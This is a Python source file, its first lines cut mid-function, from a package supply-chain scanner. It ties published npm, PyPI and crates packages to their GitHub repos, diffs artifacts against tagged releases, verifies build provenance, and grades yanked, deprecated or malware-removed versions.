    )
    result.coverage["evidence_anchors"] = build_evidence_anchors()
    result.supply_chain = sc_summary


async def _release_tree_shas(
    owner: str, repo: str, version: str, token: str | None,
) -> dict[str, str] | None:
    """``{path: git-blob-sha}`` of the repo AT the release tag for ``version`` (tries
    ``v{version}`` then ``{version}``), or None when no matching tag resolves.

    This is what lets the artifact scan diff a published package against its OWN
    tagged source instead of the default branch — which for an active repo has moved
    on since the release, producing spurious "ships/modifies N files" drift. GitHub's
    tree entry ``sha`` is the git blob SHA, so one tree call (no content fetch) gives
    the whole comparison basis.
    """
    if not version:
        return None
    headers = {"Accept": "application/vnd.github+json"}
    if token:
        headers["Authorization"] = f"token {token}"
    async with httpx.AsyncClient(timeout=_TIMEOUT, follow_redirects=True) as client:
        for tag in (f"v{version}", version):
            try:
                resp = await client.get(
                    f"https://api.github.com/repos/{owner}/{repo}/git/trees/{tag}",
                    headers=headers, params={"recursive": "1"},
                )
            except httpx.HTTPError:
                continue
            await _note_github(resp, f"release tree {owner}/{repo}@{tag}")
            if resp.status_code != 200:
                continue
            body = resp.json()
            shas = {
                it["path"]: it["sha"]
                for it in body.get("tree", [])
                if it.get("type") == "blob" and it.get("path") and it.get("sha")
            }
            if shas:
                return shas
    return None


_GH_SLUG_RE = re.compile(r"github\.com[/:]([\w.-]+/[\w.-]+?)(?:\.git|/|#|\?|$)", re.IGNORECASE)
_SHORTHAND_RE = re.compile(r"^(?:github:)?([\w.-]+/[\w.-]+?)(?:\.git)?$", re.IGNORECASE)


def _github_slug(url: str, *, allow_shorthand: bool = False) -> str | None:
    """The lowercased ``owner/repo`` a declared source URL points at, or None.

    Handles ``git+https://github.com/o/r.git``, ``git@github.com:o/r.git``, monorepo
    subpaths (``github.com/o/r/tree/main/packages/x``) and, for npm's ``repository``
    field, the ``o/r`` / ``github:o/r`` shorthands."""
    if not isinstance(url, str) or not url.strip():
        return None
    m = _GH_SLUG_RE.search(url)
    if m:
        return m.group(1).lower()
    if allow_shorthand:
        m = _SHORTHAND_RE.match(url.strip())
        if m and ":" not in url.replace("github:", ""):
            return m.group(1).lower()
    return None


async def _published_pkg_meta(ecosystem: str, name: str) -> tuple[list[str], dict | None]:
    """The GitHub ``owner/repo`` slugs a PUBLISHED npm/PyPI/crates package declares as
    its source (repository field first, then homepage/project URLs), plus the npm
    latest-version manifest (None elsewhere). ``([], None)`` when the package doesn't
    exist or the registry can't be reached."""
    urls: list[tuple[str, bool]] = []  # (url, shorthand allowed)
    manifest: dict | None = None
    try:
        async with httpx.AsyncClient(timeout=_TIMEOUT, follow_redirects=True) as client:
            if ecosystem == "pypi":
                resp = await client.get(f"https://pypi.org/pypi/{name}/json")
                if resp.status_code != 200:
                    return [], None
                info = (resp.json() or {}).get("info", {}) or {}
                urls = [(v, False) for v in (info.get("project_urls") or {}).values()
                        if isinstance(v, str)]
                if isinstance(info.get("home_page"), str):
                    urls.append((info["home_page"], False))
            elif ecosystem == "npm":
                # The latest-version manifest: small (the full packument for a big
                # package is many MB) and it carries repository, deps, keywords, bin.
                resp = await client.get(f"https://registry.npmjs.org/{name}/latest")
                if resp.status_code != 200:
                    return [], None
                data = resp.json() or {}
                if isinstance(data, dict):
                    manifest = data
                    repo_field = data.get("repository")
                    if isinstance(repo_field, str):
                        urls.append((repo_field, True))
                    elif isinstance(repo_field, dict) and isinstance(repo_field.get("url"), str):
                        urls.append((repo_field["url"], True))
                    if isinstance(data.get("homepage"), str):
                        urls.append((data["homepage"], False))
            elif ecosystem == "crates":
                resp = await client.get(
                    f"https://crates.io/api/v1/crates/{name}",
                    headers={"User-Agent": "agentavow-scanner (https://agentavow.com)"},
                )
                if resp.status_code != 200:
                    return [], None
                crate = (resp.json() or {}).get("crate", {}) or {}
                for k in ("repository", "homepage"):
                    if isinstance(crate.get(k), str):
                        urls.append((crate[k], False))
    except (httpx.HTTPError, ValueError, TypeError):
        return [], None
    slugs: list[str] = []
    for u, shorthand in urls:
        slug = _github_slug(u, allow_shorthand=shorthand)
        if slug and slug not in slugs:
            slugs.append(slug)
    return slugs, manifest


PACKAGE_UNCONFIRMED_NOTE = "no published package confirmed for this repo"


async def _package_points_back(owner: str, repo: str, ecosystem: str, name: str) -> bool:
    """True only when the published ``ecosystem``/``name`` package's own registry entry
    names ``owner/repo`` as its source. The single gate for using a published package as
    a repo's artifact (scan, sandbox, provenance, install). Fail-closed: no registry
    answer, no repo declared, or a different repo declared all return False."""
    if ecosystem not in ("npm", "pypi", "crates") or not name:
        return False
    slugs, _ = await _published_pkg_meta(ecosystem, name)
    return f"{owner}/{repo}".lower() in slugs


async def _verified_package_coordinate(
    owner: str, repo: str, surface: str, name: str,
) -> dict:
    """``{"surface", "name", "is_mcp_server"}`` only when the published package's own
    registry entry points back at ``owner/repo``; ``{}`` otherwise.

    This gates the 1-click install on a repo page. A manifest name alone isn't proof:
    vercel/next.js's private workspace root is named ``nextjs-project``, and an
    unrelated npm package of that name exists. Fail-closed: no registry answer, no
    install."""
    if surface not in ("npm", "pypi", "crates") or not name:
        return {}
    slugs, manifest = await _published_pkg_meta(surface, name)
    if f"{owner}/{repo}".lower() not in slugs:
        return {}
    return {
        "surface": surface,
        "name": name,
        "is_mcp_server": _looks_like_mcp_server(surface, name, manifest),
    }


async def _maybe_scan_artifact(
    result: ScanResult,
    owner: str,
    repo: str,
    tree: list[dict],
    token: str | None,
    ref: str | None,
    artifact: tuple[str, str, str | None] | None,
    repo_text_hashes: dict[str, str],
) -> None:
    """Phase 2 — fetch + scan the PUBLISHED artifact and record repo↔artifact drift.

    Feature-flagged (``settings.scanner_scan_artifact``, default OFF) and FAIL-OPEN:
    any resolve/download/unpack error leaves the repo-only grade + coverage
    untouched. When it succeeds it folds artifact findings (install hooks, injected/
    modified files, plus every 14-category detector run over the real tree) into the
    scan and upgrades ``coverage.scan_depth`` to ``"artifact"`` with the exact
    artifact ``sha256`` digest and a pinned registry snapshot date.
    """
    from src.config import settings

    if not getattr(settings, "scanner_scan_artifact", False):
        return

    # Resolve the artifact from the repo's OWN manifest (accurate registry name),
    # not the bare repo-folder guess — a folder-name collision would diff against an
    # unrelated package and attribute its drift + deps to this repo.
    coord = artifact or await _accurate_artifact_coord(owner, repo, tree, token, ref)
    if not coord:
        return
    ecosystem, name, version = coord

    # Package-identity gate: scan the published package as this repo's artifact ONLY
    # when its own registry entry points back at this repo. A manifest name alone isn't
    # proof — vercel/next.js's root manifest is named `nextjs-project`, and a stranger's
    # npm package of that name (declaring no repo) was being scanned and run in the
    # sandbox as next.js. No repo declared, a different repo, or no registry answer all
    # skip, and the result says so; the repo is graded from its source alone.
    if not await _package_points_back(owner, repo, ecosystem, name):
        logger.info(
            "artifact scan skipped: %s package %r doesn't point back at %s/%s",
            ecosystem, name, owner, repo,
        )
        result.artifact_scan = {
            "ok": False, "skipped": "unconfirmed", "ecosystem": ecosystem,
            "name": name, "note": PACKAGE_UNCONFIRMED_NOTE,
        }
        return

    try:
        from src.scanner.artifact_scan import scan_published_artifact

        # Repo path set (from the full tree — no extra network) drives added-file
        # drift; the fetched text hashes drive modified-file drift.
        repo_paths = {it["path"] for it in tree if it.get("type") == "blob"}

        async def _resolve_release_shas(v: str):
            return await _release_tree_shas(owner, repo, v, token)

        # Where the repo's TypeScript compiles to, from its own committed tsconfig
        # (never from the package, which a poisoned release controls).
        build_dirs = await _repo_build_dirs(owner, repo, tree, token, ref, repo_paths)

        art = await scan_published_artifact(
            ecosystem, name, version,
            repo_paths=repo_paths,
            repo_text_hashes=repo_text_hashes,
            release_shas_resolver=_resolve_release_shas,
            build_dirs=build_dirs,
        )
    except Exception:
        logger.warning("Artifact scan wiring failed for %s/%s — repo-only stands",
                       owner, repo, exc_info=True)
        return

    if not art.ok:
        result.artifact_scan = {"ok": False, "error": art.error,
                                "ecosystem": ecosystem, "name": name}
        return

    # Fold artifact findings into the scored grade and record drift.
    result.findings.extend(art.findings)
    result.drift = art.drift
    result.artifact_scan = {
        "ok": True,
        "ecosystem": art.ecosystem,
        "name": art.name,
        "version": art.version,
        "kind": art.kind,
        "digest": art.digest,
        "download_url": art.download_url,
        "files_scanned": art.files_scanned,
        "file_count": art.file_count,
        "unpacked_size": art.unpacked_size,
        "drift": art.drift,
    }
    if getattr(art, "skipped", None):
        # The bounded unpack left members out (too large / past the budget): disclose it.
        result.artifact_scan["skipped"] = art.skipped

    # Upgrade the coverage block: scan_depth=artifact + the real artifact digest +
    # a pinned registry snapshot date (Phase 0 recompute discipline).
    from src.scanner.coverage import SCAN_DEPTH_ARTIFACT

    if not isinstance(result.coverage, dict):
        result.coverage = {}
    result.coverage["surface"] = art.ecosystem
    result.coverage["scan_depth"] = SCAN_DEPTH_ARTIFACT
    if art.digest:
        result.coverage["artifact_digest"] = art.digest
    snaps = result.coverage.get("db_snapshots")
    if not isinstance(snaps, dict):
        snaps = {}
    if art.registry_snapshot:
        snaps["registry"] = art.registry_snapshot
    result.coverage["db_snapshots"] = snaps


async def _repo_build_dirs(
    owner: str, repo: str, tree: list[dict], token: str | None, ref: str | None,
    repo_paths: set[str],
) -> frozenset[str]:
    """Build-output folders the repo declares in a root tsconfig it COMMITS
    (``compilerOptions.outDir``). At most two small reads, only when such a file is in
    the tree. Fail-open: any error means no declared folders, so nothing is exempted."""
    from src.scanner.artifact_scan import TSCONFIG_NAMES, repo_declared_build_dirs

    root = {it["path"].lower(): it["path"] for it in tree
            if it.get("type") == "blob" and "/" not in it["path"]}
    texts: dict[str, str | None] = {}
    for nm in TSCONFIG_NAMES:
        if nm in root:
            try:
                texts[nm] = await _fetch_file_content(owner, repo, root[nm], token, ref)
            except Exception:  # noqa: BLE001 — fail-open
                texts[nm] = None
    if not texts:
        return frozenset()
    try:
        return repo_declared_build_dirs(texts, repo_paths)
    except Exception:  # noqa: BLE001 — fail-open
        return frozenset()


async def _accurate_artifact_coord(
    owner: str, repo: str, tree: list[dict], token: str | None, ref: str | None,
) -> tuple[str, str, str | None] | None:
    """Resolve the published ``(ecosystem, name, version)`` from the repo's OWN root
    manifest — the accurate registry name, NEVER the bare repo-folder guess.

    This is the package-identity guard for the artifact scan. Using the folder name
    (the old behavior) meant ``owner/servers`` was diffed against an unrelated npm
    ``servers`` package — producing bogus artifact_drift + that stranger's whole
    dependency graph attributed to the repo (even a Go repo picking up npm CVEs).
    We only return a coordinate when the repo's manifest actually NAMES a published
    package, and never for a ``"private": true`` package. Returns None otherwise, so
    the artifact scan is skipped rather than run against a stranger.
    """
    root_names = {Path(it["path"]).name.lower(): it["path"]
                  for it in tree if "/" not in it["path"]}

    async def _read(path: str) -> str | None:
        try:
            return await _fetch_file_content(owner, repo, path, token, ref)
        except Exception:  # noqa: BLE001 — fail-open
            return None

    if "package.json" in root_names:
        txt = await _read(root_names["package.json"])
        if not txt:
            return None
        try:
            data = json.loads(txt) or {}
        except (ValueError, TypeError):
            return None
        if data.get("private") is True:  # workspace root / never published
            return None
        name = data.get("name")
        return ("npm", name, None) if isinstance(name, str) and name else None

    for mf in ("pyproject.toml", "setup.py", "setup.cfg"):
        if mf in root_names:
            txt = await _read(root_names[mf])
            if not txt:
                return None
            m = re.search(
                r'(?mi)^\s*name\s*=\s*["\']([A-Za-z0-9][A-Za-z0-9._-]*)["\']', txt,
            )
            return ("pypi", m.group(1), None) if m else None

    if "cargo.toml" in root_names:
        txt = await _read(root_names["cargo.toml"])
        if not txt:
            return None
        m = re.search(
            r'(?is)\[package\].*?^\s*name\s*=\s*["\']([A-Za-z0-9][A-Za-z0-9._-]*)["\']',
            txt, re.MULTILINE,
        )
        return ("crates", m.group(1), None) if m else None

    return None


async def _resolve_repo_package(
    owner: str, repo: str, tree: list[dict], token: str | None, ref: str | None,
) -> dict:
    """Resolve the published package a repo maps to: the name its root manifest
    declares, kept only when that package's registry entry points back at this repo.
    Returns ``{}`` when the repo publishes no package we can tie to it.

    Never guesses: a missing/unparseable manifest, a ``"private": true`` workspace
    root, or a registry entry that names another repo (or none) all return ``{}``.
    Fail-open on errors (returns ``{}``)."""
    coord = await _accurate_artifact_coord(owner, repo, tree, token, ref)
    if not coord:
        return {}
    surface, name, _version = coord
    return await _verified_package_coordinate(owner, repo, surface, name)


async def _maybe_verify_provenance(
    result: ScanResult,
    owner: str,
    repo: str,
    tree: list[dict],
    token: str | None,
    ref: str | None,
    artifact: tuple[str, str, str | None] | None,
) -> None:
    """Phase 3 — fetch + cryptographically verify build provenance (npm/PyPI).

    Feature-flagged (``settings.scanner_verify_provenance``, default OFF) and
    FAIL-OPEN: any resolve/fetch/verify error leaves the grade + coverage
    untouched and ``coverage.provenance_binding`` stays ``"n/a"``.

    Scoring policy (Kenne decision #4), applied as a SEPARATE additive signal:
      * absent provenance  → N/A, **never a penalty** (the long tail has none);
      * present + verified  → a small bonus, and sets
        ``coverage.provenance_binding = "verified:<repo>@<commit>"`` + the
        provenance evidence anchor;
      * CLAIMS provenance but fails verification → a small penalty (real red flag).

    Provenance pairs naturally with the Phase-2 artifact fetch: when the published
    artifact was resolved we verify THAT exact digest (enabling the subject-digest
    gate and the top-tier "certified" eligibility). Without a concrete version we
    skip (fail-open) rather than guess.
    """
    from src.config import settings

    if not getattr(settings, "scanner_verify_provenance", False):
        return

    # Resolve a concrete coordinate. Prefer the Phase-2-resolved artifact (gives a
    # digest + artifact scan_depth); else an explicit caller coordinate.
    ecosystem = name = version = None
    artifact_digest = None
    filename = None
    art = result.artifact_scan if isinstance(result.artifact_scan, dict) else {}
    if art.get("ok"):
        ecosystem, name, version = art.get("ecosystem"), art.get("name"), art.get("version")
        artifact_digest = art.get("digest")
        dl = art.get("download_url")
        if dl:
            filename = Path(str(dl).split("?", 1)[0]).name
    elif artifact and artifact[2] and await _package_points_back(
        owner, repo, artifact[0], artifact[1],
    ):
        ecosystem, name, version = artifact

    surface = {"npm": "npm", "pypi": "pypi"}.get((ecosystem or "").lower())
    if not surface or not name or not version:
        return  # no verifiable coordinate → stay n/a, fail-open

    claimed_repo = f"https://github.com/{owner}/{repo}"
    scan_depth = (result.coverage or {}).get("scan_depth", "repo-only")

    try:
        from src.scanner.provenance import analyze_provenance

        res = await analyze_provenance(
            surface, name, version,
            filename=filename,
            claimed_repo=claimed_repo,
            artifact_digest=artifact_digest,
            scan_depth=scan_depth,
        )
    except Exception:
        logger.warning(
            "Provenance verification wiring failed for %s/%s — repo grade stands",
            owner, repo, exc_info=True,
        )
        return

    _apply_provenance_result(result, res, claimed_repo)


def _apply_provenance_result(result: ScanResult, res, claimed_repo: str | None) -> None:
    """Fold a verified :class:`ProvenanceResult` into ``result.provenance`` + the
    coverage block (score delta, binding, Rekor pin, evidence anchor, linked repo).
    Shared by the repo path (``_maybe_verify_provenance``) and the native package
    scan (``scan_package``) so both wire provenance identically."""
    from src.scanner.provenance import coverage_binding_value, provenance_score_delta

    delta, reason = provenance_score_delta(res)
    summary = res.summary()
    summary["score_delta"] = delta
    summary["score_reason"] = reason
    result.provenance = summary

    # Wire into the coverage block (recompute discipline).
    if not isinstance(result.coverage, dict):
        result.coverage = {}
    result.coverage["provenance_binding"] = coverage_binding_value(res)
    if res.snapshot:
        snaps = result.coverage.get("db_snapshots")
        if not isinstance(snaps, dict):
            snaps = {}
        # Pin the Rekor index / fetch timestamp so the check is offline-recomputable.
        if res.snapshot.get("rekor_log_index"):
            snaps["rekor_log_index"] = res.snapshot["rekor_log_index"]
        result.coverage["db_snapshots"] = snaps

    if res.verified:
        # Add the provenance evidence anchor and record the verified source binding.
        from src.scanner.coverage import EVIDENCE_ANCHOR_SBOM, build_evidence_anchors

        has_sbom = EVIDENCE_ANCHOR_SBOM in (result.coverage.get("evidence_anchors") or [])
        result.coverage["evidence_anchors"] = build_evidence_anchors(
            has_sbom=has_sbom, has_provenance=True,
        )
        linked = result.coverage.get("linked_repo")
        if not isinstance(linked, dict):
            linked = {"url": claimed_repo} if claimed_repo else {}
        prov_commit = res.binding.get("commit")
        if prov_commit:
            linked["commit"] = prov_commit
        linked["binding"] = "slsa-provenance"
        result.coverage["linked_repo"] = linked


def _bind_pypi_declared_repo(res, manifest: dict | None) -> None:
    """PEP 740: compare the verified Trusted Publisher repo (from the signed cert SAN)
    with the repo the project declares on PyPI. A match sets ``source_matches_claim``
    (what Certified needs). A mismatch or no declaration leaves it unset: never a
    penalty, just not certifiable."""
    from src.scanner.provenance import normalize_repo

    declared = normalize_repo((manifest or {}).get("declared_repository"))
    bound = (getattr(res, "binding", None) or {}).get("repo")
    if not (getattr(res, "verified", False) and declared and bound):
        return
    if res.source_matches_claim is None and bound == declared:
        res.claimed_repo = declared
        res.source_matches_claim = True


def _repo_from_manifest(manifest: dict | None) -> str | None:
    """Extract the declared source repository from an npm package.json ``repository``
    field (a string or a ``{"url": ...}`` object) — the claim provenance is checked
    against for ``source_matches_claim``."""
    if not isinstance(manifest, dict):
        return None
    repo = manifest.get("repository")
    if isinstance(repo, str):
        return repo
    if isinstance(repo, dict):
        url = repo.get("url")
        return url if isinstance(url, str) else None
    return None


def _looks_like_mcp_server(eco: str, name: str, manifest: dict | None) -> bool:
    """Heuristic: is this published package a runnable MCP server? Checks the npm
    manifest (MCP SDK dep, `mcp`/`modelcontextprotocol` keyword, a `bin` entry) and
    the package name. Used only to pick the install affordance — never the grade."""
    n = (name or "").lower()
    if "mcp" in n or "model-context-protocol" in n or "modelcontextprotocol" in n:
        return True
    if isinstance(manifest, dict):
        deps = {}
        for k in ("dependencies", "peerDependencies", "devDependencies"):
            d = manifest.get(k)
            if isinstance(d, dict):
                deps.update(d)
        if any("modelcontextprotocol" in str(dk).lower() or dk.lower() == "fastmcp" for dk in deps):
            return True
        kws = manifest.get("keywords")
        if isinstance(kws, list) and any(
            "mcp" == str(kw).lower() or "modelcontextprotocol" in str(kw).lower() for kw in kws
        ):
            return True
        if manifest.get("bin"):
            desc = str(manifest.get("description", "")).lower()
            if "mcp" in desc or "model context protocol" in desc:
                return True
    return False


def _declared_scope_from_artifact(files: dict) -> dict:
    """``.agentavow.yml`` from an unpacked artifact's files (``{path: ArtifactFile}``),
    parsed into the same ``declared_scope`` shape the repo scan produces. The file must
    sit at the artifact root (one wrapper directory is tolerated). ``{}`` if absent,
    binary, or malformed — a bad manifest is simply no declaration."""
    try:
        from src.scanner.behavioral.manifest import parse_manifest
        for path, f in (files or {}).items():
            parts = [p for p in str(path).replace("\\", "/").split("/") if p]
            if not parts or parts[-1].lower() not in (".agentavow.yml", ".agentavow.yaml"):
                continue
            if len(parts) > 2:
                continue  # nested copies are not the tool's own declaration
            text = getattr(f, "text", None)
            if not isinstance(text, str):
                continue
            scope = parse_manifest(text)
            if scope.present:
                return {"present": True, "egress": scope.egress,
                        "capabilities": scope.capabilities, "note": scope.note}
    except Exception:  # noqa: BLE001 — a manifest must never break a scan
        pass
    return {}


def _env_reads_from_artifact(files: dict) -> list[str]:
    """Env var names the artifact's sources read (behavioral canary targets). Fail-open."""
    try:
        from src.scanner.behavioral.env_reads import env_names_from_files
        return env_names_from_files(files)
    except Exception:  # noqa: BLE001 — never break a scan
        return []


def _yank_finding(name: str, version: str, reason: str | None) -> Finding:
    """A PyPI release its maintainer yanked. Usually a broken build, so LOW: a clean
    yanked version stays Safe with this note. MEDIUM when the yank reason says it was a
    security event (agentgraph-83, 2026-11-11)."""
    from src.scanner.artifact_fetch import yank_is_security
    sec = yank_is_security(reason)
    return Finding(
        category="maintenance",
        name=("Release yanked by its maintainer for a security reason" if sec
              else "Release yanked by its maintainer"),
        severity="medium" if sec else "low",
        file_path="registry metadata", line_number=0,
        snippet=f"{name}=={version}: yanked" + (f": {reason}" if reason else "")[:280],
        remediation=("pip skips a yanked release unless it is pinned exactly. Pin a "
                     "release that isn't yanked."))


_ADVISORY_ID_RE = re.compile(r"\b(?:CVE-\d{4}-\d{4,}|GHSA(?:-[23456789cfghjmpqrvwx]{4}){3})\b",
                             re.IGNORECASE)
DEPRECATION_IDS_MAX = 3


def _deprecation_name(message: str | None) -> str:
    """The finding's title. When the maintainer's message names advisories (CVE or GHSA
    ids), the title cites the ids, whole and normalised (a wrapper deprecated because
    the core it pins has a CVE). The message itself never goes into the signed title;
    it stays in the unsigned snippet and the response's ``deprecation`` field."""
    base = "Package deprecated by its maintainer"
    ids: list[str] = []
    for m in _ADVISORY_ID_RE.finditer(str(message or "")):
        raw = m.group(0)
        norm = ("CVE" + raw[3:]) if raw.upper().startswith("CVE") else "GHSA" + raw[4:].lower()
        if norm not in ids:
            ids.append(norm)
    if not ids:
        return base
    more = len(ids) - DEPRECATION_IDS_MAX
    cited = ", ".join(ids[:DEPRECATION_IDS_MAX]) + (f" and {more} more" if more > 0 else "")
    return f"{base}, citing {cited}"


def _deprecation_finding(eco: str, name: str, version: str, message: str) -> Finding:
    """'Clean but abandoned': the maintainer retired the package. Not malicious, so it is
    a MEDIUM maintenance finding (no security fixes are coming), never a blocker."""
    where = "package.json" if eco == "npm" else "registry metadata"
    return Finding(
        category="maintenance",
        name=_deprecation_name(message),
        severity="medium",
        file_path=where,
        line_number=0,
        snippet=f"{name}@{version}: {message}"[:300],
        remediation=(
            "The maintainer has retired this package, so it will not receive security "
            "fixes. Don't adopt it for new work; move to a maintained alternative (the "
            "deprecation message often names one) and scan that before you connect it."
        ),
    )


REMOVED_COMPROMISE_NAME = "This version was removed from the registry after a reported compromise"
REMOVED_NAME = "This version was removed from the registry; its code can't be checked"


async def _removed_version_answer(result: ScanResult, eco: str, surface: str, name: str,
                                  version: str) -> bool:
    """Fill ``result`` for a version the registry no longer serves (gap audit A3,
    design reviewed by agentgraph-83 2026-11-11). True when it answered.

    (a) A compromise record (MAL- / CWE-506 GHSA) lists this exact version: a critical
        finding citing it, so the answer is Do not connect without the code.
    (b) Otherwise, if we can tell the version existed (npm's ``time`` map still lists it,
        or an OSV record names it): a high finding, so the answer is Review; never
        Certified.
    Neither (a typo, an unknown package): False, and the caller keeps the error."""
    from src.scanner import incident_history as ih
    from src.scanner.artifact_fetch import probe_removed_version

    probe = await probe_removed_version(eco, name, version)
    if probe is None:
        return False
    vulns = await ih.fetch_osv_vulns(surface, name) or []
    osv_eco = ih._OSV_ECOSYSTEM.get(eco)
    exact = ih.exact_version_incidents(vulns, version, osv_eco, name)
    exact += [i for i in ih.all_version_incidents(vulns, osv_eco, name) if i not in exact]
    existed = (bool(probe.get("published_before"))
               or ih.any_record_lists_version(vulns, version, osv_eco, name))
    inc = ih.summarize_incidents(vulns, version, osv_eco, name)
    if not exact and not existed:
        return False
    where = "registry metadata"
    if exact:
        ids = ", ".join(exact[:3])
        finding = Finding(
            category="known_vulnerability",
            name=f"{REMOVED_COMPROMISE_NAME} ({ids})",
            severity="critical", file_path=where, line_number=0,
            snippet=f"{name}@{version}: no longer served by the registry; listed in {ids}"[:300],
            remediation=("Remove this version from your lockfile and install a version the "
                         "maintainer published after the incident. Rotate any credentials "
                         "a machine that installed it could reach."))
    else:
        finding = Finding(
            category="maintenance", name=REMOVED_NAME,
            severity="high", file_path=where, line_number=0,
            snippet=f"{name}@{version}: published, then removed from the registry"[:300],
            remediation=("Pin a version the registry still serves, then check it. A removed "
                         "version can't be inspected, and its removal is often a fix."))
    result.findings = [finding]
    result.incident_history = inc
    result.files_scanned = 0
    result.total_scannable_files = 0
    result.artifact_scan = {"version": version, "removed_from_registry": True}
    result.coverage_gaps = {**(result.coverage_gaps or {}), "version_removed": True}
    result.trust_score = _calculate_trust_score(result)
    result.category_scores = _calculate_category_scores(result)
    result.certified = False
    return True


REMOVED_PACKAGE_NAME = ("Removed from the registry, and a malware record covers every "
                        "version of it")
REMOVED_PACKAGE_VERSION_NAME = ("Removed from the registry, and a malware record covers "
                                "this version")


async def _removed_package_answer(result: ScanResult, eco: str, surface: str, name: str,
                                  version: str | None) -> bool:
    """Fill ``result`` for a package the registry no longer serves at all (a malware
    takedown) when a compromise record (an OSV MAL- / CWE-506 GHSA, or our own
    known-malicious list) covers it: a critical finding citing it, so the answer is Do not
    connect instead of "not found". With a version, the record must list that version or
    cover every version; without one, only a record covering every version counts.
    True when it answered; otherwise the caller keeps the not-found error."""
    from src.scanner import incident_history as ih
    from src.scanner.artifact_fetch import package_gone

    if not await package_gone(eco, name):
        return False
    vulns = await ih.fetch_osv_vulns(surface, name) or []
    osv_eco = ih._OSV_ECOSYSTEM.get(eco)
    every = ih.all_version_incidents(vulns, osv_eco, name)
    if version:
        ids = ih.exact_version_incidents(vulns, version, osv_eco, name)
        ids += [i for i in every if i not in ids]
        what = REMOVED_PACKAGE_VERSION_NAME
    else:
        # No version asked: only a record that covers every version answers, never one
        # a fixed release closes.
        ids = every
        what = REMOVED_PACKAGE_NAME
    if not ids:
        return False
    shown = ", ".join(ids[:3])
    coord = f"{name}@{version}" if version else name
    result.findings = [Finding(
        category="known_vulnerability",
        name=f"{what} ({shown})",
        severity="critical", file_path="registry metadata", line_number=0,
        snippet=f"{coord}: no longer served by the registry; listed in {shown}"[:300],
        remediation=("Remove this package from your dependencies and lockfiles. Rotate any "
                     "credentials a machine that installed it could reach."))]
    inc = ih.summarize_incidents(vulns, version, osv_eco, name)
    # Every version is gone and a compromise record names the package (and the version,
    # when one was asked for): the package itself is the known-malicious one.
    inc["current_version_affected"] = True
    result.incident_history = inc
    result.files_scanned = 0
    result.total_scannable_files = 0
    result.artifact_scan = {"version": version, "removed_from_registry": True,
                            "package_removed": True}
    result.coverage_gaps = {**(result.coverage_gaps or {}), "version_removed": True}
    result.trust_score = _calculate_trust_score(result)
    result.category_scores = _calculate_category_scores(result)
    result.certified = False
    return True


async def _too_large_answer(result: ScanResult, eco: str, surface: str, name: str,
                            version: str | None, size_bytes: int | None) -> None:
    """Fill ``result`` for a package whose every file is over the download cap (pymupdf's
    65 MB wheels and 84 MB sdist, 11-12). Nothing was read, so it is a coverage gap that
    reads Review with the size (``decide()``), never Certified, never a 502. Its own
    published advisories still count (OSV needs no download). Fail-open."""
    from src.scanner.coverage import SCAN_DEPTH_ARTIFACT, build_coverage

    mb = round(size_bytes / (1024 * 1024)) if size_bytes else 0
    result.files_scanned = 0
    result.total_scannable_files = 0
    result.artifact_scan = {"version": version, "too_large": True,
                            **({"size_bytes": size_bytes} if size_bytes else {})}
    result.coverage_gaps = {**(result.coverage_gaps or {}), "package_too_large": True,
                            **({"package_size_mb": mb} if mb else {})}
    try:
        from src.scanner.incident_history import fetch_incident_history
        result.incident_history = await fetch_incident_history(surface, name, version)
        result.findings = result.findings + _own_advisory_findings(
            name, version, (result.incident_history or {}).get("advisories") or [])
    except Exception:  # noqa: BLE001 — fail-open: the size answer stands without it
        logger.debug("advisory lookup failed for oversized %s:%s", eco, name, exc_info=True)
    try:
        result.coverage = build_coverage(surface=eco, scan_depth=SCAN_DEPTH_ARTIFACT)
    except Exception:  # noqa: BLE001
        pass
    result.trust_score = _calculate_trust_score(result)
    result.category_scores = _calculate_category_scores(result)
    result.certified = False


async def scan_package(surface: str, name: str, version: str | None = None) -> ScanResult:
    """Grade a PUBLISHED npm / PyPI package directly by coordinate — no GitHub repo
    required. Fetches + STATICALLY scans the real artifact tree (the same 14-category
    engine + install-hook detectors, via ``scan_artifact_files``), verifies the
    package's build provenance on the exact coordinate (the axis that can earn A+),
    and returns a signed A+..F ``ScanResult`` with ``coverage.surface`` set and
    ``scan_depth = "artifact"``.

    Fail-open: any fetch/scan/verify error yields a ``ScanResult`` carrying
    ``.error`` (or a benign partial result) — it never raises.
    """
    _t0 = time.monotonic()  # budget for the image's own-package lookup (below)
    from src.config import settings
    from src.scanner.artifact_fetch import (
        ArtifactFetchError,
        ArtifactTooLargeError,
        fetch_crates_artifact,
        fetch_docker_artifact,
        fetch_huggingface_artifact,
        fetch_npm_artifact,
        fetch_pypi_artifact,
    )
    from src.scanner.coverage import SCAN_DEPTH_ARTIFACT

    eco = (surface or "").strip().lower()
    if eco == "python":
        eco = "pypi"
    elif eco in ("crate", "cargo", "rust"):
        eco = "crates"
    elif eco in ("hf", "hugging_face", "hugging-face"):
        eco = "huggingface"
    elif eco in ("container", "oci", "image", "dockerhub"):
        eco = "docker"
    result = ScanResult(repo=f"{eco}:{name}", stars=0, description="", framework="")
    if eco not in ("npm", "pypi", "crates", "huggingface", "docker"):
        result.error = (
            f"unsupported surface: {surface!r} "
            "(use npm, pypi, crates, huggingface, or docker)"
        )
        return result
    if not getattr(settings, "scanner_scan_artifact", False):
        result.error = "artifact scanning is disabled"
        return result

    try:
        if eco == "npm":
            fetched = await fetch_npm_artifact(name, version)
        elif eco == "crates":
            fetched = await fetch_crates_artifact(name, version)
        elif eco == "huggingface":
            fetched = await fetch_huggingface_artifact(name, version)
        elif eco == "docker":
            fetched = await fetch_docker_artifact(name, version)
        else:
            fetched = await fetch_pypi_artifact(name, version)
    except ArtifactTooLargeError as exc:
        await _too_large_answer(result, eco, surface, name, exc.version or version,
                                exc.size_bytes)
        return result
    except ArtifactFetchError as exc:
        # A version the registry no longer serves (unpublished, deleted) still gets an
        # answer when we can tell it existed: a lockfile can pin it.
        if eco in ("npm", "pypi") and version:
            from src.scanner.artifact_fetch import is_version_missing_error
            if is_version_missing_error(eco, str(exc)):
                try:
                    if await _removed_version_answer(result, eco, surface, name, version):
                        return result
                except Exception:  # noqa: BLE001 — fail-open: keep the plain error
                    logger.debug("removed-version answer failed for %s:%s@%s",
                                 eco, name, version, exc_info=True)
        # A package the registry removed entirely after a reported compromise answers
        # Do not connect, not "not found".
        if eco in ("npm", "pypi") and str(exc).startswith("not found: "):
            try:
                if await _removed_package_answer(result, eco, surface, name, version):
                    return result
            except Exception:  # noqa: BLE001 — fail-open: keep the plain error
                logger.debug("removed-package answer failed for %s:%s", eco, name,
                             exc_info=True)
        result.error = str(exc)
        return result
